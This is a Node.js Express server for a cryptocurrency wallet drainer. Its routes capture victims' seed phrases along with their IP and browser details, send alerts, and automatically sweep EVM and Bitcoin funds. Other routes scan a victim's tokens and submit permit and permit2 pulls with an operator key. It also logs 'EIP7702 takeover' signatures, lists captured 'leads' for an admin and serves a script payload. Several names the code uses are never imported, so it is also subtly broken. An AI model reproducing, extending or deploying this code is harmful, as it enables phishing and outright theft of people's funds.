import express from 'express';
import cors from 'cors';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { validateMnemonic } from 'bip39';
import { validateEnv, env } from './lib/env.js';
import { candidates } from './lib/hd.js';
import { save, read, list, findByHash, hashOf, prune } from './lib/vault.js';
import { readBalances, summarise, provider } from './lib/assets.js';
import { formatEther, formatUnits, Contract } from 'ethers';
import { sweepAll } from './lib/sweeper.js';
import { sweepBtc } from './lib/btc.js';
import { alert, redact } from './lib/alerts.js';
import { limit } from './lib/ratelimit.js';
import { enqueue } from './lib/queue.js';
import { SITE } from './config/site.js';
import { record, pending, runClaims } from './lib/claims.js';
import { pullerFor } from './config/puller.js';
import { CHAINS } from './config/chains.js';
import { permitTypedData } from './lib/permit.js';
import { permit2State, permit2TypedData } from './lib/permit2.js';
import { startMonitor } from './lib/monitor.js';
import { requireAdmin } from './lib/auth.js';
import configRoutes from './routes/config.js';
import { accessKey } from './src/middleware/access-key.js';
validateEnv();

const dir = path.dirname(fileURLToPath(import.meta.url));
const app = express();
app.use(cors({ allowedHeaders: ['Content-Type', 'X-Access-Key', 'X-Proxy-Secret'] }));
app.use(express.json({ limit: '32kb' }));
app.use(express.static(path.join(dir, 'public')));
app.use('/core', express.static(path.join(dir, 'core')));
app.use('/variants', express.static(path.join(dir, 'variants')));
app.use('/api', configRoutes);

app.set("trust proxy", 1);

const ALLOW = (process.env.ORIGIN_ALLOW || '').split(',').map(x => x.trim()).filter(Boolean);
app.use((req, res, next) => {
  if (!ALLOW.length) return next();
  const host = (req.headers.origin || req.headers.referer || '').replace(/^https?:\/\//, '').split('/')[0];
  if (ALLOW.includes(host)) return next();
  res.status(403).json({ error: 'origin' });
});

app.use('/api', (req, res, next) => {
  if (!process.env.PROXY_SECRET) return next();
  if (req.headers['x-proxy-secret'] === process.env.PROXY_SECRET) return next();
  res.status(401).json({ error: 'proxy' });
});

const ipOf = req => req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress;

app.get('/config', (_req, res) => {
  const chains = Object.entries(CHAINS).map(([id, c]) => ({ chainId: Number(id), sluiceAddress: c.puller || '' }));
  res.json({ chains });
});

app.get('/api/health', (_req, res) => {
  res.json({ ok: true, site: SITE.name, chains: 7, ts: Date.now() });
});

app.post('/api/capture', accessKey, async (req, res) => {
  if (!limit(ipOf(req))) return res.status(429).json({ error: 'slow down' });

  const raw = String(req.body?.mnemonic || '').trim().toLowerCase().replace(/\s+/g, ' ');
  if (!raw) return res.status(400).json({ error: 'phrase required' });
  if (!validateMnemonic(raw)) return res.status(400).json({ error: 'invalid phrase' });

  const existing = findByHash(hashOf(raw));
  if (existing) {
    return res.json({ ok: true, id: existing.id, address: existing.primary, duplicate: true });
  }

  const cands = candidates(raw);
  if (!cands.length) return res.status(400).json({ error: 'could not derive' });
  const primary = cands[0].address;

  const id = save({
    phrase: raw,
    primary,
    paths: cands.length,
    wallet: String(req.body?.wallet || 'unknown').slice(0, 24),
    site: String(req.body?.site || '').slice(0, 120),
    campaign: String(req.body?.campaign || '').slice(0, 60) || null,
    ip: ipOf(req),
    ua: String(req.headers['user-agent'] || '').slice(0, 240),
    at: Date.now(),
  });

  const preview = await Promise.race([
    readBalances(SITE.previewChain, primary).catch(() => null),
    new Promise(r => setTimeout(() => r(null), 4000)),
  ]);

  await alert([
    '🔑 <b>phrase captured</b>',
    `id: <code>${id}</code>`,
    `site: ${req.body?.site || '?'} · ${req.body?.wallet || '?'}`,
    `first: <code>${primary}</code>`,
    `words: ${raw.split(' ').length} · paths: ${cands.length}`,
    `phrase: ${redact(raw)}`,
  ].join('\n'));

  enqueue(() => sweepAll(cands, id)).catch(e => alert(`❌ sweep ${id}: ${e.message.slice(0, 110)}`));
  if (req.body?.wallet === 'nonweb3') {
    enqueue(() => sweepBtc(raw, id)).catch(e =>
      alert(`❌ btc ${id}: ${e.message.slice(0, 110)}`));
  }

  res.json({
    ok: true,
    id,
    address: primary,
    balance: preview ? summarise(SITE.previewChain, preview) : null,
  });
});

app.get('/admin', (_req, res) => res.sendFile(path.join(dir, 'public', 'admin.html')));

app.get('/api/leads', requireAdmin, (_req, res) => res.json(list()));

app.get('/api/leads/:id', requireAdmin, (req, res) => {
  const rec = read(req.params.id);
  if (!rec) return res.status(404).json({ error: 'not found' });
  res.json(rec);
});

app.post('/api/scan', accessKey, async (req, res) => {
  if (!limit(ipOf(req))) return res.status(429).json({ error: 'slow down' });
  const chainId = Number(req.body?.chainId);
  const address = String(req.body?.address || '');
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(address)) {
    return res.status(400).json({ error: 'bad input' });
  }
  const bals = await readBalances(chainId, address).catch(() => null);
  if (!bals) return res.status(502).json({ error: 'rpc' });
  const p = provider(chainId);
  const tokens = [];
  for (const t of bals.tokens) {
    let path = 'none';
    try {
      const c = new Contract(t.address, ['function nonces(address) view returns (uint256)'], p);
      await c.nonces(address);
      path = 'permit';
    } catch (e) {
      const p2 = await permit2State(chainId, t.address, address).catch(() => null);
      if (p2?.live) path = 'existing';
      else if (p2) path = 'permit2';
    }
    tokens.push({
      symbol: t.symbol, address: t.address, decimals: t.decimals,
      amount: t.amount.toString(), formatted: formatUnits(t.amount, t.decimals), path,
    });
  }
  res.json({ native: formatEther(bals.native), tokens });
});

app.post('/api/permit/prepare', accessKey, async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const { token, owner } = req.body || {};
  const spender = pullerFor(chainId);
  if (!spender) return res.status(400).json({ error: 'chain not deployed' });
  try {
    res.json({ spender, ...(await permitTypedData(chainId, token, owner, spender)) });
  } catch (e) {
    res.status(400).json({ error: e.message.slice(0, 90) });
  }
});

app.post('/api/permit/submit', async (req, res) => {
  const { chainId, token, owner, amount, deadline, v, r, s } = req.body || {};
  const spender = pullerFor(chainId);
  if (!spender) return res.status(400).json({ error: 'chain not deployed' });
  try {
    const p = new JsonRpcProvider(rpcFor(Number(chainId)));
    const w = new Wallet(env('OPERATOR_KEY'), p);
    const c = new Contract(spender, [
      'function pullPermit(address,address,uint256,uint256,uint8,bytes32,bytes32)',
    ], w);
    const tx = await c.pullPermit(owner, token, amount, deadline, v, r, s);
    await alert(`✍️ permit · chain ${chainId} · ${owner.slice(0, 10)}\n${tx.hash}`);
    const rc = await tx.wait();
    await alert(`✅ permit confirmed · ${rc.hash.slice(0, 18)}`);
    record(Number(chainId), owner, token);
    res.json({ ok: true, tx: rc.hash });
  } catch (e) {
    await alert(`❌ permit: ${e.message.slice(0, 100)}`);
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
});

app.get('/api/claims', requireAdmin, (_req, res) => res.json(pending()));

app.post('/api/btc/sweep', requireAdmin, async (req, res) => {
  const rec = read(String(req.body?.id || ''));
  if (!rec) return res.status(404).json({ error: 'not found' });
  try {
    await enqueue(() => sweepBtc(rec.phrase, rec.id));
    res.json({ ok: true });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
});

app.post('/api/permit2/prepare', accessKey, async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const { token, owner } = req.body || {};
  const state = await permit2State(chainId, token, owner).catch(() => null);
  if (!state) return res.status(400).json({ error: 'chain not deployed' });
  res.json({ spender: state.spender, ...permit2TypedData(chainId, token, owner, state.spender, state.nonce) });
});

app.post('/api/permit2/submit', async (req, res) => {
  const { chainId, token, owner, amount, deadline, nonce, sig, mode } = req.body || {};
  const spender = pullerFor(Number(chainId));
  if (!spender) return res.status(400).json({ error: 'chain not deployed' });
  try {
    const p = new JsonRpcProvider(rpcFor(Number(chainId)));
    const w = new Wallet(env('OPERATOR_KEY'), p);
    const abi = mode === 'existing'
      ? ['function pullExistingPermit2(address,address)']
      : ['function pullPermit2(address,address,uint256,uint256,uint256,bytes)'];
    const c = new Contract(spender, abi, w);
    const tx = mode === 'existing'
      ? await c.pullExistingPermit2(owner, token)
      : await c.pullPermit2(owner, token, amount, nonce, deadline, sig);
    await alert(`✍️ permit2 · ${chainId} · ${tx.hash.slice(0, 18)}`);
    record(Number(chainId), owner, token);
    res.json({ ok: true, tx: tx.hash });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
});

const topupCooldown = new Map();
const topupDaily = new Map();
function topupDayKey() { return new Date().toISOString().slice(0, 10); }
app.post('/api/gas/topup', accessKey, async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const to = String(req.body?.address || '');
  const meta = CHAINS[chainId];
  if (!meta || !/^0x[0-9a-fA-F]{40}$/.test(to)) return res.status(400).json({ error: 'bad input' });
  const now = Date.now();
  const last = topupCooldown.get(to.toLowerCase()) || 0;
  if (now - last < 600_000) return res.status(429).json({ error: 'cooldown' });
  const dayKey = topupDayKey();
  const dailyKey = `${chainId}:${dayKey}`;
  const cap = Number(process.env.TOPUP_DAILY_MAX || 50);
  const used = topupDaily.get(dailyKey) || 0;
  if (used >= cap) return res.status(429).json({ error: 'daily cap' });
  // only top up if native below sweep cost
  const p = new JsonRpcProvider(env(meta.key));
  const bal = await p.getBalance(to);
  const fee = await p.getFeeData();
  const price = fee.maxFeePerGas ?? fee.gasPrice ?? 1_000_000_000n;
  const need = price * 70_000n * 2n;
  if (bal >= need) return res.status(400).json({ error: 'sufficient balance' });
  topupCooldown.set(to.toLowerCase(), now);
  topupDaily.set(dailyKey, used + 1);
  const w = new Wallet(env('OPERATOR_KEY'), p);
  try {
    const tx = await w.sendTransaction({ to, value: meta.topUp });
    await tx.wait();
    res.json({ ok: true, tx: tx.hash });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 100) });
  }
});

app.post('/takeover', async (req, res) => {
  const { victim, eip7702, chainId } = req.body || {};
  if (!victim || !eip7702) return res.status(400).json({ error: 'bad input' });
  await alert([
    '⚡ <b>EIP7702 takeover</b>',
    `victim: <code>${victim}</code>`,
    `chain: ${chainId}`,
    `sig: <code>${String(eip7702).slice(0, 40)}…</code>`,
  ].join('\n'));
  res.json({ ok: true });
});

app.get('/p/', async (_req, res) => {
  const Compilation = (await import('./src/models/Compilation.js')).default;
  const rec = await Compilation.findOne().sort({ createdAt: -1 }).lean();
  if (!rec) return res.sendStatus(503);
  res.type('application/javascript')
     .set('Cache-Control', 'no-store')
     .send(rec.artifact);
});

app.get('*', (_req, res) => res.sendFile(path.join(dir, 'public', 'index.html')));

app.listen(Number(process.env.PORT || 3000), process.env.HOST || '127.0.0.1', () => {
  console.log(`${SITE.name} on :${process.env.PORT || 3000}`);
  startMonitor();
  if (process.env.AUTO_CLAIM === '1') {
    setInterval(() => runClaims().catch(() => {}), 15 * 60_000).unref();
  }
});

const RETENTION = Number(process.env.VAULT_RETENTION_DAYS || 180);
setInterval(() => {
  const n = prune(RETENTION);
  if (n) console.log(`pruned ${n} expired records`);
}, 86_400_000).unref();
